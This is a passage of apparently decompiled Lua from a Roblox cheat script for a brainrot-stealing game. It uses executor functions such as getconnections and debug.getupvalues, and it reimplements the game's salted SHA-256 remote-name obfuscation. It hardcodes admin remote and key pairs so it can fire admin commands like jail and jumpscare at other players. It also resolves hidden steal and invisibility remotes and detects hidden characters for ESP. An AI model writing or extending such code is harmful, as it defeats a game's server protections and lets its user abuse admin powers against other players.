          if isfile and isfile(v_378) then
            v_377 = httpService2:JSONDecode(readfile(v_378))
          end
        end
        fn_93()
        return v_377
      end
      config2.read = profiler:Wrap("Config / Read + decode", config2.read, "elapsed")
      config2.writeData = function(p_310, p_311)
        local v_379 = config2.exists(p_310)
        if not v_379 then
          return false
        end
        local function fn_94()
          if writefile then
            config2._folders()
            writefile(config2.dir .. "/" .. v_379.file, httpService2:JSONEncode(p_311))
          end
        end
        fn_94()
        return true
      end
      config2.writeData = profiler:Wrap("Config / Encode + write", config2.writeData, "elapsed")
      config2.create = function(p_312)
        local v_380 = tostring(p_312 or ""):gsub("^%s+", ""):gsub("%s+$", "")
        if v_380 == "" then
          return false, "Empty name"
        end
        if config2.exists(v_380) then
          return false, "Name taken"
        end
        config2.list[#config2.list + 1] = { name = v_380, file = config2._uniqueFile(v_380) }
        config2.writeData(v_380, config2._snapshot())
        if not config2.active then
          config2.active = v_380
        end
        config2._saveState()
        return true
      end
      config2.importData = function(p_313, p_314)
        local v_381 = tostring(p_313 or ""):gsub("^%s+", ""):gsub("%s+$", "")
        if v_381 == "" then
          return false, "Empty name"
        end
        if config2.exists(v_381) then
          return false, "Name taken"
        end
        local str_16 = "table"
        if type(p_314) ~= str_16 then
          return false, "Bad data"
        end
        local rec_12 = { config = type(p_314.config) == "table" and p_314.config or nil }
        local v_382 = type(p_314.accent) == "table"
        local v_383
        if v_382 then
          local tbl_52 = {}
          local v_384 = config2._cf193(p_314.accent[1])
          local v_385 = config2._cf193(p_314.accent[2])
          local v_386 = config2._cf193
          local v_387 = p_314.accent[3]
          tbl_52[1] = v_384
          tbl_52[2] = v_385
          do
            local values = table.pack(v_386(v_387))
            table.move(values, 1, values.n, 3, tbl_52)
          end
          v_383 = tbl_52
        else
          v_383 = v_382
        end
        rec_12.accent = v_383 or nil
        local str_17 = "table"
        local tbl_53 = type(p_314.accent2) == str_17
        if tbl_53 then
          tbl_53 = {}
          local v_388 = config2._cf193(p_314.accent2[1])
          local v_389 = config2._cf193(p_314.accent2[2])
          local v_390 = config2._cf193
          local v_391 = p_314.accent2[3]
          tbl_53[1] = v_388
          tbl_53[2] = v_389
          do
            local values = table.pack(v_390(v_391))
            table.move(values, 1, values.n, 3, tbl_53)
          end
        end
        rec_12.accent2 = tbl_53 or nil
        local str_18 = "table"
        rec_12.keybinds = type(p_314.keybinds) == str_18 and p_314.keybinds or nil
        rec_12.pos = config2._cleanPos(p_314.pos)
        rec_12.windows = config2._cleanWindows(p_314.windows)
        config2.list[#config2.list + 1] = { name = v_381, file = config2._uniqueFile(v_381) }
        config2.writeData(v_381, rec_12)
        config2._saveState()
        return true
      end
      config2.rename = function(p_315, p_316)
        local v_392 = tostring(p_316 or ""):gsub("^%s+", ""):gsub("%s+$", "")
        if v_392 == "" then
          return false, "Empty name"
        end
        local v_393 = config2.exists(p_315)
        if not v_393 then
          return false, "Not found"
        end
        if config2.exists(v_392) then
          return false, "Name taken"
        end
        v_393.name = v_392
        if config2.active == p_315 then
          config2.active = v_392
        end
        if config2.autoload == p_315 then
          config2.autoload = v_392
        end
        config2._saveState()
        return true
      end
      config2.delete = function(p_317)
        local v_394 = nil
        for k_31, el_49 in ipairs(config2.list) do
          if el_49.name == p_317 then
            v_394 = k_31
            break
          else
            v_394 = nil
          end
        end
        if not v_394 then
          return false
        end
        local v_395 = config2.list[v_394]
        local function fn_95()
          local v_396 = config2.dir .. "/" .. v_395.file
          if delfile and isfile and isfile(v_396) then
            delfile(v_396)
          end
        end
        fn_95()
        table.remove(config2.list, v_394)
        if config2.active == p_317 then
          config2.active = config2.list[1] and config2.list[1].name or nil
        end
        if config2.autoload == p_317 then
          config2.autoload = nil
        end
        config2._saveState()
        return true
      end
      config2.setActive = function(p_318)
        if not config2.exists(p_318) then
          return false
        end
        config2.active = p_318
        v_340 = nil
        config2._saveState()
        return true
      end
      config2.setAutoload = function(p_319)
        if p_319 ~= nil and not config2.exists(p_319) then
          return false
        end
        config2.autoload = p_319
        config2._saveState()
        return true
      end
      config2.autosave = function()
        local function fn_96()
          if not writefile then
            return
          end
          local v_397 = config2._activePath()
          if not v_397 then
            if #config2.list == 0 then
              config2.active = nil
              config2.create("Default")
            else
              config2.active = config2.list[1].name
              config2._saveState()
            end
            v_397 = config2._activePath()
            if not v_397 then
              return
            end
          end
          local v_398 = httpService2:JSONEncode(config2._snapshot())
          if v_398 == v_340 then
            return
          end
          v_340 = v_398
          config2._folders()
          writefile(v_397, v_398)
        end
        fn_96()
      end
      config2.autosave = profiler:Wrap("Config / Autosave", config2.autosave, "elapsed")
      config2.saveNow = function()
        v_340 = nil
        config2.autosave()
      end
      config2.resetActive = function()
        local v_399 = config2._activePath()
        local function fn_97()
          if v_399 and writefile then
            writefile(v_399, httpService2:JSONEncode({ config = {} }))
          end
        end
        fn_97()
        v_340 = nil
      end
      protectedCall(profiler:Wrap("Startup / Config state load", function()
        if isfile and isfile(config2.state) then
          local v_428 = httpService2:JSONDecode(readfile(config2.state))
          if type(v_428) == "table" then
            config2.active = v_428.active
            config2.autoload = v_428.autoload
            if type(v_428.list) == "table" then
              config2.list = v_428.list
            end
            local str_22 = "table"
          end
        end
      end, "elapsed"))
    end
    if #config2.list == 0 then
      config2.list[1] = { name = "Default", file = "Default.json" }
      config2.active = "Default"
      config2.autoload = "Default"
      config2._saveState()
    end
    local v_429 = config2.autoload or config2.active
    if v_429 and config2.exists(v_429) then
      config2.active = v_429
      config2._apply(config2.read(v_429))
    end
    local accent4 = CarbonTheme.Accent
    do
      local flag_21 = false
      local num_27 = 0
      persistState = function()
        if flag_21 then
          return
        end
        flag_21 = true
        task.defer(function()
          local v_430 = 0.2 - os.clock() - num_27
          if v_430 > 0 then
            task.wait(v_430)
          end
          flag_21 = false
          num_27 = os.clock()
          config2.autosave()
        end)
      end
    end
    local fn_101
    fn_101 = function(target6, p_335)
      if type(p_335) == "table" and p_335[1] then
        target6.Position = UDim2.new(p_335[3] or 0, p_335[1], p_335[4] or 0, p_335[2])
        if p_335[5] and p_335[5] > 0 then
          target6.Size = UDim2.new(0, p_335[5], 0, p_335[6] or target6.Size.Y.Offset)
        end
      end
    end
    local running2 = true
    local tbl_54 = {}
    local trackConnection2
    trackConnection2 = function(p_336)
      tbl_54[#tbl_54 + 1] = p_336
      return p_336
    end
    local actions = {}
    actions.getStealingSpeed = function()
      local speed = tonumber(settings.stealingSpeedValue)
      if not speed or speed ~= speed then
        return 31
      end
      return math.clamp(speed, 0, 35)
    end
    local state2 = {
      brainrots = {},
      byPrompt = {},
      adminRemote = nil,
      adminKey = nil,
      steal = { active = false, name = "", startedAt = 0 },
      cachedPlayers = players2:GetPlayers(),
    }
    trackConnection2(players2.PlayerAdded:Connect(function(p_337)
      if not table.find(state2.cachedPlayers, p_337) then
        state2.cachedPlayers[#state2.cachedPlayers + 1] = p_337
      end
    end))
    trackConnection2(players2.PlayerRemoving:Connect(function(p_338)
      local v_431 = table.find(state2.cachedPlayers, p_338)
      if v_431 then
        table.remove(state2.cachedPlayers, v_431)
      end
    end))
    state2.noPaint = { HumanoidRootPart = true, __HITBOX = true }
    state2.invisCache = setmetatable({}, { __mode = "k" })
    actions.isCharacterHidden = function(p_339)
      if not p_339 then
        return false
      end
      local invisCache2 = state2.invisCache
      local startedAt3 = os.clock()
      local v_432 = invisCache2[p_339]
      if v_432 and startedAt3 - v_432.t < 0.25 then
        return v_432.v
      end
      local v_433 = p_339:GetAttribute("InvisibilityLevel")
      local v_434 = type(v_433) == "number" and v_433 > 0
      local flag_22 = false
      if v_434 then
        flag_22 = true
        for _, el_50 in ipairs(p_339:GetChildren()) do
          if el_50:IsA("Model") then
            local num_28 = 0
            for _, el_51 in ipairs(el_50:GetDescendants()) do
              if el_51:IsA("BasePart") then
                num_28 += 1
                if 2 <= num_28 then
                  flag_22 = false
                  break
                end
              end
            end
          end
          if flag_22 then
            continue
          end
          break
        end
      end
      invisCache2[p_339] = { t = startedAt3, v = flag_22 }
      return flag_22
    end
    actions._cf195 = function(p, D)
      if typeof(p) ~= "Color3" then
        return D
      end
      local F, m, q = p:ToHSV()
      if q >= 0.45 and q * 0.6 + m * 0.4 >= 0.4 then
        return p
      end
      if m < 0.08 then
        return D
      end
      return Color3.fromHSV(F, math.max(m, 0.55), 0.95)
    end
    state2.espFallback1 = Color3.fromRGB(120, 110, 255)
    state2.espFallback2 = Color3.fromRGB(77, 208, 225)
    actions.getHighlightFolder = function()
      local hlHolder2 = state2.hlHolder
      if hlHolder2 and hlHolder2.Parent then
        return hlHolder2
      end
      local folder = Instance.new("Folder")
      folder.Name = httpService:GenerateGUID(false)
      local function fn_102()
        folder.Parent = getUiRoot()
      end
      fn_102()
      state2.hlHolder = folder
      return folder
    end
    local tbl_55 = {}
    do
      local band2 = bit32.band
      local byte2 = string.byte
      local rep2 = string.rep
      local sub2 = string.sub
      local pack2 = string.pack
      local format2 = string.format
      local char2 = string.char
      local concat2 = table.concat
      local create2 = table.create
      create2(64, 0)
      local hashSHABlocks = profiler:Wrap("Hash / SHA-256 blocks", function(hash, message, first, last)
        local band, bxor, bnot = bit32.band, bit32.bxor, bit32.bnot
        local rrotate, rshift = bit32.rrotate, bit32.rshift
        local constants = {
          1116352408,
          1899447441,
          3049323471,
          3921009573,
          961987163,
          1508970993,
          2453635748,
          2870763221,
          3624381080,
          310598401,
          607225278,
          1426881987,
          1925078388,
          2162078206,
          2614888103,
          3248222580,
          3835390401,
          4022224774,
          264347078,
          604807628,
          770255983,
          1249150122,
          1555081692,
          1996064986,
          2554220882,
          2821834349,
          2952996808,
          3210313671,
          3336571891,
          3584528711,
          113926993,
          338241895,
          666307205,
          773529912,
          1294757372,
          1396182291,
          1695183700,
          1986661051,
          2177026350,
          2456956037,
          2730485921,
          2820302411,
          3259730800,
          3345764771,
          3516065817,
          3600352804,
          4094571909,
          275423344,
          430227734,
          506948616,
          659060556,
          883997877,
          958139571,
          1322822218,
          1537002063,
          1747873779,
          1955562222,
          2024104815,
          2227730452,
          2361852424,
          2428436474,
          2756734187,
          3204031479,
          3329325298,
        }
        local words = table.create(64, 0)
        for offset = first or 1, last or #message, 64 do
          for index = 1, 16 do
            local position = offset + (index - 1) * 4
            local a, b, c, d = string.byte(message, position, position + 3)
            words[index] = a * 16777216 + b * 65536 + c * 256 + d
          end
          for index = 17, 64 do
            local a, b = words[index - 15], words[index - 2]
            local small0 = bxor(rrotate(a, 7), rrotate(a, 18), rshift(a, 3))
            local small1 = bxor(rrotate(b, 17), rrotate(b, 19), rshift(b, 10))
            words[index] = (words[index - 16] + small0 + words[index - 7] + small1) % 4294967296
          end
          local a, b, c, d, e, f, g, h = table.unpack(hash, 1, 8)
          for index = 1, 64 do
            local sum1 = bxor(rrotate(e, 6), rrotate(e, 11), rrotate(e, 25))
            local choice = bxor(band(e, f), band(bnot(e), g))
            local temp1 = (h + sum1 + choice + constants[index] + words[index]) % 4294967296
            local sum0 = bxor(rrotate(a, 2), rrotate(a, 13), rrotate(a, 22))
            local majority = bxor(band(a, b), band(a, c), band(b, c))
            local temp2 = (sum0 + majority) % 4294967296
            h, g, f, e, d, c, b, a =
              g, f, e, (d + temp1) % 4294967296, c, b, a, (temp1 + temp2) % 4294967296
          end
          local values = { a, b, c, d, e, f, g, h }
          for index = 1, 8 do
            hash[index] = (hash[index] + values[index]) % 4294967296
          end
        end
      end, "sync")
      local hashSHADigest = profiler:Wrap("Hash / SHA-256 digest", function(p_340)
        local tbl_56 =
          { 1779033703, 3144134277, 1013904242, 2773480762, 1359893119, 2600822924, 528734635, 1541459225 }
        local v_435 = #p_340
        local v_436 = v_435 % 64
        if v_435 >= 64 then
          hashSHABlocks(tbl_56, p_340, 1, v_435 - v_436)
        end
        local v_437 = band2(v_436 + 32, 4294967232)
        local v_438 = v_436 == 0 and "" or sub2(p_340, -v_436)
        local tbl_57 = {}
        local v_439 = rep2("\0", (v_437 - v_436 - 9) % 64)
        tbl_57[1] = v_438
        tbl_57[2] = "\128"
        tbl_57[3] = v_439
        do
          local values =
            table.pack(pack2(">I4I4", math.floor(v_435 / 536870912), (v_435 * 8) % 4294967296))
          table.move(values, 1, values.n, 4, tbl_57)
        end
        local v_440 = concat2(tbl_57)
        hashSHABlocks(tbl_56, v_440, 1, #v_440)
        local v_441 = create2(8)
        for idx_22 = 1, 8 do
          v_441[idx_22] = format2("%08x", tbl_56[idx_22])
        end
        return concat2(v_441)
      end, "sync")
      local jobIdOrZero = game.JobId ~= "" and game.JobId or "00000000-0000-0000-0000-000000000000"
      local jobIdLen = #jobIdOrZero
      local jobIdOffsets = create2(jobIdLen)
      for i = 1, jobIdLen do
        jobIdOffsets[i] = byte2(jobIdOrZero, i) % 95
      end
      local hashNameEncoding = profiler:Wrap("Hash / Name encoding", function(rawName)
        local len = #rawName
        local chars = create2(len)
        local offsetIdx = 0
        for i = 1, len do
          local b = byte2(rawName, i)
          if b == 47 then
            chars[i] = char2(b)
          else
            chars[i] = char2(32 + (b - 32 + jobIdOffsets[offsetIdx % jobIdLen + 1]) % 95)
            offsetIdx += 1
          end
        end
        return concat2(chars)
      end, "sync")
      local startupRemoteFolderWait, netFolderResult =
        protectedCall(profiler:Wrap("Startup / Remote folder wait", function()
          return replicatedStorage:WaitForChild("Packages", 60):WaitForChild("Net", 60)
        end, "elapsed"))
      local netFolder = startupRemoteFolderWait and netFolderResult or nil
      local hashSalt = "36bc48de-ccc6-4666-af4b-7d3bd46d6aa7" .. jobIdOrZero
      local remoteCache = {}
      local hashCache = {}
      local hashLookupInclCache = profiler:Wrap("Hash / Lookup incl cache", function(remoteName, prefix)
        local digest = hashCache[remoteName]
        if not digest then
          digest = hashSHADigest(hashNameEncoding(remoteName) .. hashSalt)
          hashCache[remoteName] = digest
        end
        return prefix .. digest
      end, "sync")
      local adminCandidates = {
        {
          Remote = "1558a067-b6e6-434b-9d08-15c86e074019",
          Key = "31e22262-a1a7-4f5f-b66c-551d0b72bbc5",
        },
        {
          Remote = "7f75af2a-1216-4237-b376-083f07f000c9",
          Key = "5de09977-5fee-4669-bf61-a08ed7c0d38f",
        },
        {
          Remote = "a434c202-a33e-49b9-80a0-4957c24b60b8",
          Key = "fcec6acb-8d1e-4fa1-8d84-fbe0f52f5f0c",
        },
      }
      local netRemoteResolution = profiler:Wrap("Net / Remote resolution", function(remoteName, prefix)
        local fullName = prefix .. remoteName
        local cached = remoteCache[fullName]
        if cached and cached.Parent then
          return cached
        end
        local resolved = netFolder
          and (netFolder:FindFirstChild(fullName) or netFolder:FindFirstChild(hashLookupInclCache(remoteName, prefix)))
          or nil
        if resolved then
          remoteCache[fullName] = resolved
        end
        return resolved
      end, "sync")
      local resolveRemoteEvent = function(remoteName)
        return netRemoteResolution(remoteName, "RE/")
      end
      local resolveRemoteFunction = function(remoteName)
        return netRemoteResolution(remoteName, "RF/")
      end
      local cachedAdminRemote = nil
      local cachedAdminKey = nil
      tbl_55.admin = function()
        if cachedAdminRemote and cachedAdminRemote.Parent then
          return cachedAdminRemote, cachedAdminKey
        end
        for _, entry in ipairs(adminCandidates) do
          local remote = resolveRemoteFunction(entry.Remote)
          if remote then
            cachedAdminRemote = remote
            cachedAdminKey = entry.Key
            return remote, entry.Key
          end
        end
        return nil, nil
      end
      tbl_55.admin = profiler:Wrap("Net / Admin resolution", tbl_55.admin, "sync")
      local remoteAliases = {
        UseItem = "UseItem",
        Notify = "NotificationService/Notify",
        Heartbeat = "Tools/Cooldown",
        Sort = "InventoryService/Sort",
        GrappleUse = "75c9466d-e4c0-4b02-b26a-c3615fcc1e42",
        StealStart = "StealStart",
        ["9fa05fe7-a2e5-4c18-b7da-e0be9d86b8ed"] = "StealStart",
        ["ff02b37e-b624-4a38-895c-0c2fcf031e02"] = "StealStart",
        InvisCloak = "InvisCloak",
        ["a4dfd6ca-a49f-45da-8d79-ea40a3c0733b"] = "InvisCloak",
        ["a8ce5ca6-60fa-4138-95d3-2895950cd7b0"] = "InvisCloak",
      }
      tbl_55.hash = function(remoteName)
        return hashLookupInclCache(remoteName, "RE/")
      end
      tbl_55.salt = function()
        return "36bc48de-ccc6-4666-af4b-7d3bd46d6aa7"
      end
      tbl_55.ensureSalt = function()
        return true
      end
      local connRemotePatterns = {
        ["UseItem"] = "BeeLauncherController$",
        ["NotificationService/Notify"] = "NotificationController$",
        ["Tools/Cooldown"] = "Controllers%.ItemController$",
        ["Tools/Flash/Effects"] = "FlashbangController$",
      }
      local function resolveByConnection(remoteKey)
        local pattern = connRemotePatterns[remoteKey]
        if not pattern or not netFolder or type(getconnections) ~= "function" then
          return nil
        end
        local cacheKey = "CONN/" .. remoteKey
        local cached = remoteCache[cacheKey]
        if cached and cached.Parent then
          return cached
        end
        for _, child in ipairs(netFolder:GetChildren()) do
          if child:IsA("RemoteEvent") then
            local ok, conns = protectedCall(getconnections, child.OnClientEvent)
            if ok and type(conns) == "table" then
              for _, c in ipairs(conns) do
                local fn = c.Function
                if fn then
                  local src = debug.info(fn, "s")
                  if type(src) == "string" and src:match(pattern) then
                    remoteCache[cacheKey] = child
                    return child
                  end
                end
              end
            end
          end
        end
        return nil
      end
      local function findRemoteUpvalue(fn)
        if type(fn) ~= "function" or type(debug) ~= "table" or type(debug.getupvalues) ~= "function" then
          return nil
        end
        local ok, ups = protectedCall(debug.getupvalues, fn)
        if not ok or type(ups) ~= "table" then
          return nil
        end
        for _, val in pairs(ups) do
          if typeof(val) == "Instance" and val:IsA("RemoteEvent") and val.Parent then
            return val
          end
        end
        return nil
      end
      local function resolveByUpvalue(remoteKey)
        local cacheKey = "UPVAL/" .. remoteKey
        local cached = remoteCache[cacheKey]
        if cached and cached.Parent then
          return cached
        end
        local found = nil
        if remoteKey == "StealStart" and type(getconnections) == "function" then
          local plots = workspace:FindFirstChild("Plots")
          if plots then
            for _, d in ipairs(plots:GetDescendants()) do
              if d:IsA("ProximityPrompt") then
                local ok, conns = protectedCall(getconnections, d.PromptButtonHoldBegan)
                if ok and type(conns) == "table" then
                  for _, c in ipairs(conns) do
                    local fn = c.Function
                    if fn then
                      local src = debug.info(fn, "s")
                      if type(src) == "string" and src:find("AnimalPrompt") then
                        found = findRemoteUpvalue(fn)
                        if found then
                          break
                        end
                      end
                    end
                  end
                end
              end
              if found then
                break
              end
            end
          end
        elseif remoteKey == "InvisCloak" then
          local plr = localPlayer or services.Players.LocalPlayer
          local containers = { plr and plr.Character, plr and plr:FindFirstChildOfClass("Backpack") }
          for _, container in ipairs(containers) do
            if container then
              local tool = container:FindFirstChild("Invisibility Cloak")
              if tool and tool:IsA("Tool") and type(getconnections) == "function" then
                local ok, conns = protectedCall(getconnections, tool.Activated)
                if ok and type(conns) == "table" then
                  for _, c in ipairs(conns) do
                    found = findRemoteUpvalue(c.Function)
                    if found then
                      break
                    end
                  end
                end
              end
            end
            if found then
              break
            end
          end
        end
        if found and found.Parent then
          remoteCache[cacheKey] = found
          return found
        end
        return nil
      end
      tbl_55.refresh = function()
        table.clear(remoteCache)
        table.clear(hashCache)
        cachedAdminRemote = nil
        cachedAdminKey = nil
      end
      tbl_55.get = function(key, classType)
        if key == "Admin" then
          return (tbl_55.admin())
        end
        local resolvedKey = remoteAliases[key] or key
        if classType ~= "RemoteFunction" then
          local byConn = resolveByConnection(resolvedKey)
          if byConn then
            return byConn
          end
          local byUpval = resolveByUpvalue(resolvedKey)
          if byUpval then
            return byUpval
          end
        end
        if classType == "RemoteFunction" then
          return resolveRemoteFunction(resolvedKey)
        end
        return resolveRemoteEvent(resolvedKey)
      end
    end
    tbl_55.wait = function(p_351, p_352, p_353, p_354)
      local num_30 = 1
      local v_460 = p_353 or 45
      for idx_25 = num_30, v_460 do
        local v_461 = tbl_55.get(p_351, p_352)
        if v_461 then
          return v_461
        end
        task.wait(p_354 or 1)
      end
      return nil
    end
    tbl_55.wait = profiler:Wrap("Net / Wait for remote", tbl_55.wait, "elapsed")
    local tbl_61 = { "balloon", "ragdoll", "rocket", "inverse", "tiny", "jail", "jumpscare" }
    local rec_14 = { tiny = "🤏", jail = "🔒", rocket = "🚀", ragdoll = "💫", balloon = "🎈" }
    local tbl_62 = { "tiny", "jail", "rocket", "ragdoll", "balloon" }
    local rec_15 = { ragdoll = "RagdollIcon" }
    local plots
    local startedAt4 = os.clock()
    replicatedStorage:WaitForChild("Packages", 10)
    plots = world2:WaitForChild("Plots", 10)
    profiler:Measure("Startup / Package + plot wait", os.clock() - startedAt4, "elapsed")
    local rec_16 = nil
    local v_462 = nil
    local v_463 = nil
    local v_464 = nil
    protectedCall(profiler:Wrap("Startup / Data modules", function()
      local datas = replicatedStorage:WaitForChild("Datas")
      rec_16 = {
        AnimalsData = require(datas:WaitForChild("Animals")),
        NumberUtils = require(replicatedStorage:WaitForChild("Utils"):WaitForChild("NumberUtils")),
        GameData = require(datas:WaitForChild("Game")),
        MutationsData = require(datas:WaitForChild("Mutations")),
        TraitsData = require(datas:WaitForChild("Traits")),
      }
    end, "elapsed"))
    local fn_105
    fn_105 = function(p_355, p_356, p_357)
      if not rec_16 then
        return 0
      end
      local v_465 = rec_16.AnimalsData[p_355]
      if not v_465 then
        return 0
      end
      local generation = v_465.Generation
      if not generation then
        local gameData = rec_16.GameData
        generation = v_465.Price
          * (gameData and gameData.Game and gameData.Game.AnimalGanerationModifier or 0)
      end
      local v_466 = p_356 and rec_16.MutationsData
      local num_31 = 1
      if v_466 then
        local v_467 = rec_16.MutationsData[p_356]
        if v_467 then
          num_31 = 1 + v_467.Modifier
        end
      end
      local v_468 = p_357 and rec_16.TraitsData
      local flag_23 = false
      if v_468 then
        for _, el_53 in pairs(p_357) do
          local v_469 = rec_16.TraitsData[el_53]
          if v_469 then
            if el_53 == "Sleepy" then
              flag_23 = true
            else
              num_31 += v_469.MultiplierModifier
            end
          end
        end
      end
      local v_470 = generation * num_31
      if flag_23 then
        v_470 *= 0.5
      end
      return math.round(v_470)
    end
    local function fn_106()
      v_462 = require(replicatedStorage.Controllers.CharacterController)
    end
    fn_106()
    local function fn_107()
      v_464 = require(replicatedStorage.Controllers.PlotController)
    end
    fn_107()
    local function fn_108()
      v_463 = require(replicatedStorage.Datas.AdminCommands.jumpscare)
    end
    fn_108()
    local function fn_109()
      state2.playerMouse = require(replicatedStorage.Packages.PlayerMouse)
    end
    fn_109()
    local fn_110
    local v_471 = nil
    fn_110 = function()
      if v_471 then
        return v_471
      end
      local playerScripts = localPlayer2:FindFirstChild("PlayerScripts")
      playerScripts = playerScripts and playerScripts:FindFirstChild("PlayerModule")
      if not playerScripts then
        return nil
      end
      local v_472 = require(playerScripts)
      if not v_472 then
        return nil
      end
      local getGetControls = function()
        return v_472:GetControls()
      end
      local v_473 = getGetControls()
      if v_473 then
        v_471 = v_473
      end
      return v_471
    end
    actions.getCharacterRoot = function()
      local character = localPlayer2.Character
      local humanoid = character and character:FindFirstChildOfClass("Humanoid")
      if not humanoid or humanoid.Health <= 0 then
        return nil
      end
      return character:FindFirstChild("HumanoidRootPart") or character.PrimaryPart
    end
    do
      local v_474 = nil
      local v_475 = nil
      local v_476 = nil
      local v_477 = nil
      local flag_24 = true
      local flag_25 = false
      local flag_26 = false
      local v_478 = nil
      local tbl_63 = {}
      local tbl_64 = {}
      local tbl_65 = {}
      local tbl_66 = {}
      local connection3 = nil
      local function fn_111(p_358)
        for _, el_54 in ipairs(p_358) do
          el_54:Disconnect()
        end
        table.clear(p_358)
      end
      local function fn_112()
        for k_33, el_55 in pairs(tbl_66) do
          el_55.connection:Disconnect()
          if k_33.Parent then
            k_33.Enabled = el_55.enabled
          end
        end
        table.clear(tbl_66)
      end
      local getParent = function(character)
        return character ~= nil and character.Parent ~= nil and character == localPlayer2.Character
      end
      actions._cf198 = function(character, tool)
        character = character or localPlayer2.Character
        if not getParent(character) or flag_25 or flag_26 or state2.resetting or character == v_477 then
          return false
        end
        local humanoid = character:FindFirstChildOfClass("Humanoid")
        if not humanoid or humanoid.Health <= 0 or humanoid:GetState() == Enum.HumanoidStateType.Dead then
          return false
        end
        if tool and (not tool:IsA("Tool") or not tool.Parent) then
          return false
        end
        return true
      end
      local function fn_113(instance5)
        if not flag_24 or not instance5:IsA("Tool") or not instance5.Parent then
          return
        end
        if instance5.Parent ~= v_474 and instance5.Parent ~= v_476 then
          return
        end
        if actions._cf198(v_474, instance5) then
          return
        end
        if not tbl_66[instance5] then
          tbl_66[instance5] = {
            enabled = instance5.Enabled,
            connection = instance5:GetPropertyChangedSignal("Enabled"):Connect(function()
              if flag_24 and not actions._cf198(nil, instance5) and instance5.Enabled then
                instance5.Enabled = false
              end
            end),
          }
        end
        instance5.Enabled = false
        if getParent(v_474) and instance5.Parent == v_474 and v_476 and v_476.Parent == localPlayer2 then
          instance5.Parent = v_476
        end
      end
      local function fn_114(p_359)
        if p_359 then
          for _, el_56 in ipairs(p_359:GetChildren()) do
            fn_113(el_56)
          end
        end
      end
      local onT13getpropertychangedsignalparentconnect = function()
        if not flag_24 then
          return
        end
        local v_479 = not getParent(localPlayer2.Character) and "unavailable"
          or not actions._cf198() and "reset"
          or false
        if v_478 == v_479 then
          return
        end
        v_478 = v_479
        if v_478 then
          fn_114(v_476)
          fn_114(v_474)
        else
          fn_112()
        end
      end
      local function fn_115(p_360)
        if not flag_24 then
          return
        end
        fn_111(tbl_65)
        v_475 = p_360
        if p_360 then
          local onT36 = function()
            if v_475 ~= p_360 then
              return
            end
            local v_480 = p_360.Health <= 0
            if not v_480 then
              local dead = Enum.HumanoidStateType.Dead
              v_480 = p_360:GetState() == dead
            end
            if v_480 then
              flag_25 = true
            end
            onT13getpropertychangedsignalparentconnect()
          end
          tbl_65[#tbl_65 + 1] = p_360.HealthChanged:Connect(onT36)
          tbl_65[#tbl_65 + 1] = p_360.StateChanged:Connect(onT36)
          tbl_65[#tbl_65 + 1] = p_360.Died:Connect(function()
            if v_475 == p_360 then
              flag_25 = true
              onT13getpropertychangedsignalparentconnect()
            end
          end)
          onT36()
        else
          onT13getpropertychangedsignalparentconnect()
        end
      end
      local onS140 = function(p_361)
        if not flag_24 or p_361 ~= localPlayer2.Character then
          return
        end
        fn_111(tbl_64)
        fn_111(tbl_65)
        v_474 = p_361
        v_475 = nil
        flag_25 = false
        flag_26 = false
        if p_361 then
          tbl_64[#tbl_64 + 1] = p_361
            :GetPropertyChangedSignal("Parent")
            :Connect(onT13getpropertychangedsignalparentconnect)
          tbl_64[#tbl_64 + 1] = p_361.ChildAdded:Connect(function(p_362)
            if p_361 ~= v_474 then
              return
            end
            if p_362:IsA("Humanoid") then
              fn_115(p_362)
            elseif p_362:IsA("Tool") and not actions._cf198(p_361, p_362) then
              fn_113(p_362)
            end
          end)
          tbl_64[#tbl_64 + 1] = p_361.ChildRemoved:Connect(function(p_363)
            if p_361 == v_474 and p_363 == v_475 then
              fn_115(nil)
            end
          end)
          fn_115(p_361:FindFirstChildOfClass("Humanoid"))
          if not actions._cf198(p_361) then
            fn_114(p_361)
          end
        else
          onT13getpropertychangedsignalparentconnect()
        end
      end
      local function fn_116(p_364)
        if not flag_24 then
          return
        end
        if connection3 then
          connection3:Disconnect()
          connection3 = nil
        end
        v_476 = p_364
        if p_364 then
          connection3 = p_364.ChildAdded:Connect(function(p_365)
            if flag_24 and not actions._cf198(nil, p_365) then
              fn_113(p_365)
            end
          end)
        end
        if not actions._cf198() then
          fn_114(p_364)
          fn_114(v_474)
        end
      end
      actions._cf199 = function(p_366)
        state2.resetting = p_366 == true
        v_477 = state2.resetting and localPlayer2.Character or nil
        onT13getpropertychangedsignalparentconnect()
      end
      actions.equipTool = function(p_367, instance6)
        local character2 = localPlayer2.Character
        if
          not actions._cf198(character2, instance6)
          or not p_367
          or p_367 ~= v_475
          or not instance6
          or not instance6:IsA("Tool")
        then
          return false
        end
        local v_481 = instance6.Parent ~= character2
        if v_481 then
          v_481 = not (v_476 and v_476.Parent == localPlayer2 and instance6.Parent == v_476)
        end
        if v_481 then
          return false
        end
        if instance6.Parent ~= character2 then
          p_367:EquipTool(instance6)
        end
        return actions._cf198(character2, instance6) and instance6.Parent == character2
      end
      actions.activateTool = function(instance7)
        if
          not actions._cf198(nil, instance7)
          or not instance7
          or not instance7:IsA("Tool")
          or instance7.Parent ~= localPlayer2.Character
          or not instance7.Enabled
        then
          return false
        end
        instance7:Activate()
        return true
      end
      actions._cf202 = function()
        flag_24 = false
        fn_111(tbl_63)
        fn_111(tbl_64)
        fn_111(tbl_65)
        if connection3 then
          connection3:Disconnect()
          connection3 = nil
        end
        fn_112()
      end
      tbl_63[#tbl_63 + 1] = localPlayer2.CharacterAdded:Connect(onS140)
      tbl_63[#tbl_63 + 1] = localPlayer2.CharacterRemoving:Connect(function(p_368)
        if p_368 == v_474 then
          flag_26 = true
          onT13getpropertychangedsignalparentconnect()
        end
      end)
      tbl_63[#tbl_63 + 1] = localPlayer2.ChildAdded:Connect(function(instance8)
        if instance8:IsA("Backpack") and instance8.Parent == localPlayer2 then
          fn_116(instance8)
        end
      end)
      tbl_63[#tbl_63 + 1] = localPlayer2.ChildRemoved:Connect(function(p_369)
        if p_369 == v_476 then
          fn_116(nil)
        end
      end)
      onS140(localPlayer2.Character)
      fn_116(localPlayer2:FindFirstChildOfClass("Backpack"))
    end
    do
      local heartbeat = runService3.Heartbeat
      local connect = heartbeat.Connect
      local positionHistory = profiler:Wrap("Position history", function()
        local root = actions.getCharacterRoot()
        if state2.historyCharacter ~= localPlayer2.Character then
          state2.positionHistory = {}
          state2.historyCharacter = localPlayer2.Character
        end
        if not root then
          return
        end
        local history = state2.positionHistory or {}
        state2.positionHistory = history
        local now = os.clock()
        if #history == 0 or now - history[#history].time >= 0.05 then
          history[#history + 1] = { time = now, position = root.Position, cframe = root.CFrame }
